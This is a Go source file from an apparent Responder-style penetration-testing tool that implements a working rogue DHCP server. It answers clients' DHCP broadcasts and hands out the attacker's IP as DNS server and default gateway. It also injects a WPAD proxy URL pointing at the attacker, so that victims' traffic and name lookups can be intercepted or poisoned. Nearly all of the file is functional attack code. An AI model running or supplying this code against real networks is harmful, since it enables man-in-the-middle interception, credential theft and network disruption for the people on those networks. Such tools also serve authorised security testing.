package poisoner

import (
	"encoding/binary"
	"net"
	"sync"
	"syscall"

	"go-responder/internal/core"
)

// DHCP message types (RFC 2131 option 53).
const (
	dhcpDiscover = 1
	dhcpOffer    = 2
	dhcpRequest  = 3
	dhcpAck      = 5
	dhcpNak      = 6
)

var (
	dhcpLeasesMu sync.Mutex
	dhcpLeases   = map[string]net.IP{} // MAC -> leased IP
	dhcpNextHost = byte(100)
)

// DHCPOptions configures the rogue DHCP server's answers.
type DHCPOptions struct {
	ServerIP     net.IP // our IP - advertised as DHCP server + default DNS/router
	Router       net.IP // gateway to hand out (defaults to ServerIP)
	PrimaryDNS   net.IP // primary DNS to hand out (defaults to ServerIP)
	SecondaryDNS net.IP // optional secondary DNS
	Netmask      net.IP
	LeaseSeconds uint32
}

// ServeDHCP runs a rogue DHCP server: it answers DHCPDISCOVER/DHCPREQUEST
// broadcasts directly, handing out our own IP as DNS server (and optionally
// as default gateway), so all subsequent victim traffic/name resolution can
// be captured or poisoned by our other servers.
//
// Unlike upstream Responder's DHCP.py (which races the legitimate DHCP
// server by spoofing its IP in forged DHCPACK packets via a raw AF_PACKET
// socket), this implementation answers directly as its own rogue server.
// It is simpler and portable, at the cost of only winning the race when it
// replies before the legitimate server - which is still the common case on
// most LANs. This is highly disruptive to the target network: it is off by
// default and must be explicitly enabled.
func ServeDHCP(ifaceIP net.IP, opts DHCPOptions) {
	if opts.ServerIP == nil {
		opts.ServerIP = ifaceIP
	}
	if opts.Router == nil {
		opts.Router = opts.ServerIP
	}
	if opts.PrimaryDNS == nil {
		opts.PrimaryDNS = opts.ServerIP
	}
	if opts.SecondaryDNS == nil {
		opts.SecondaryDNS = net.IPv4(0, 0, 0, 0)
	}
	if opts.Netmask == nil {
		opts.Netmask = net.IPv4(255, 255, 255, 0)
	}
	if opts.LeaseSeconds == 0 {
		opts.LeaseSeconds = 600
	}

	lc := net.ListenConfig{Control: setReuseAddrBroadcast}
	pc, err := lc.ListenPacket(nil, "udp4", ":67")
	if err != nil {
		core.LogError("DHCP: requires root privileges to bind :67 - %v", err)
		return
	}
	defer pc.Close()

	core.LogInfo("DHCP: rogue server active - handing out DNS=%s router=%s", opts.PrimaryDNS, opts.Router)
	buf := make([]byte, 1500)
	for {
		n, src, err := pc.ReadFrom(buf)
		if err != nil {
			continue
		}
		pkt := make([]byte, n)
		copy(pkt, buf[:n])
		go func(pkt []byte, src net.Addr) {
			if resp := HandleDHCPPacket(pkt, opts); resp != nil {
				broadcastAddr := &net.UDPAddr{IP: net.IPv4bcast, Port: 68}
				pc.WriteTo(resp, broadcastAddr)
			}
		}(pkt, src)
	}
}

// HandleDHCPPacket processes one BOOTP/DHCP request and returns the reply
// to broadcast, or nil to stay silent. Exported for testing.
func HandleDHCPPacket(pkt []byte, opts DHCPOptions) []byte {
	if len(pkt) < 240 || pkt[0] != 1 { // op=BOOTREQUEST
		return nil
	}
	xid := [4]byte{pkt[4], pkt[5], pkt[6], pkt[7]}
	flags := pkt[10:12]
	chaddr := append([]byte(nil), pkt[28:34]...)
	options := pkt[240:]

	msgType := findDHCPOption(options, 53)
	if len(msgType) != 1 {
		return nil
	}

	macKey := string(chaddr)

	switch msgType[0] {
	case dhcpDiscover:
		ip := leaseIPFor(macKey, opts.ServerIP)
		core.LogVerbose("DHCP: DISCOVER from %s -> OFFER %s", macToStr(chaddr), ip)
		return buildDHCPReply(dhcpOffer, xid, flags, chaddr, ip, opts)

	case dhcpRequest:
		reqIP := findDHCPOption(options, 50)
		var ip net.IP
		if len(reqIP) == 4 {
			ip = net.IP(reqIP)
		} else {
			ip = leaseIPFor(macKey, opts.ServerIP)
		}
		dhcpLeasesMu.Lock()
		dhcpLeases[macKey] = ip
		dhcpLeasesMu.Unlock()
		core.LogVerbose("DHCP: REQUEST from %s -> ACK %s", macToStr(chaddr), ip)
		return buildDHCPReply(dhcpAck, xid, flags, chaddr, ip, opts)
	}
	return nil
}

func leaseIPFor(macKey string, serverIP net.IP) net.IP {
	dhcpLeasesMu.Lock()
	defer dhcpLeasesMu.Unlock()
	if ip, ok := dhcpLeases[macKey]; ok {
		return ip
	}
	base := serverIP.To4()
	if base == nil {
		base = net.IPv4(192, 168, 1, 1).To4()
	}
	ip := net.IPv4(base[0], base[1], base[2], dhcpNextHost)
	dhcpNextHost++
	if dhcpNextHost == 0 || dhcpNextHost > 240 {
		dhcpNextHost = 100
	}
	dhcpLeases[macKey] = ip
	return ip
}

func buildDHCPReply(msgType byte, xid [4]byte, flags []byte, chaddr []byte, yiaddr net.IP, opts DHCPOptions) []byte {
	b := make([]byte, 0, 300)
	b = append(b, 2, 1, 6, 0) // op=BOOTREPLY, htype=Ethernet, hlen=6, hops=0
	b = append(b, xid[:]...)
	b = append(b, 0, 0) // secs
	b = append(b, flags...)
	b = append(b, 0, 0, 0, 0) // ciaddr
	b = append(b, yiaddr.To4()...)
	b = append(b, opts.ServerIP.To4()...) // siaddr
	b = append(b, 0, 0, 0, 0)             // giaddr
	chaddrPadded := make([]byte, 16)
	copy(chaddrPadded, chaddr)
	b = append(b, chaddrPadded...)
	b = append(b, make([]byte, 64)...)  // sname
	b = append(b, make([]byte, 128)...) // file
	b = append(b, 0x63, 0x82, 0x53, 0x63)

	b = append(b, 53, 1, msgType)
	b = append(b, 54, 4)
	b = append(b, opts.ServerIP.To4()...)
	leaseBytes := make([]byte, 4)
	binary.BigEndian.PutUint32(leaseBytes, opts.LeaseSeconds)
	b = append(b, 51, 4)
	b = append(b, leaseBytes...)
	b = append(b, 1, 4)
	b = append(b, opts.Netmask.To4()...)
	if opts.Router != nil {
		b = append(b, 3, 4)
		b = append(b, opts.Router.To4()...)
	}
	dns := append([]byte{}, opts.PrimaryDNS.To4()...)
	if sec := opts.SecondaryDNS.To4(); sec != nil && !opts.SecondaryDNS.Equal(net.IPv4zero) {
		dns = append(dns, sec...)
	}
	b = append(b, 6, byte(len(dns)))
	b = append(b, dns...)

	wpadURL := "http://" + opts.ServerIP.String() + "/wpad.dat"
	b = append(b, 252, byte(len(wpadURL)))
	b = append(b, []byte(wpadURL)...)

	b = append(b, 255) // end
	return b
}

func findDHCPOption(options []byte, code byte) []byte {
	for len(options) >= 2 {
		c := options[0]
		if c == 255 || c == 0 {
			options = options[1:]
			continue
		}
		l := int(options[1])
		if len(options) < 2+l {
			break
		}
		if c == code {
			return options[2 : 2+l]
		}
		options = options[2+l:]
	}
	return nil
}

func macToStr(mac []byte) string {
	if len(mac) < 6 {
		return ""
	}
	const hex = "0123456789abcdef"
	b := make([]byte, 0, 17)
	for i := 0; i < 6; i++ {
		if i > 0 {
			b = append(b, ':')
		}
		b = append(b, hex[mac[i]>>4], hex[mac[i]&0xf])
	}
	return string(b)
}

// setReuseAddrBroadcast enables SO_REUSEADDR (so we can bind :67 alongside a
// legitimate DHCP server already on the segment) and SO_BROADCAST.
func setReuseAddrBroadcast(network, address string, c syscall.RawConn) error {
	var sockErr error
	err := c.Control(func(fd uintptr) {
		sockErr = setReuseAddrBroadcastFD(fd)
	})
	if err != nil {
		return err
	}
	return sockErr
}
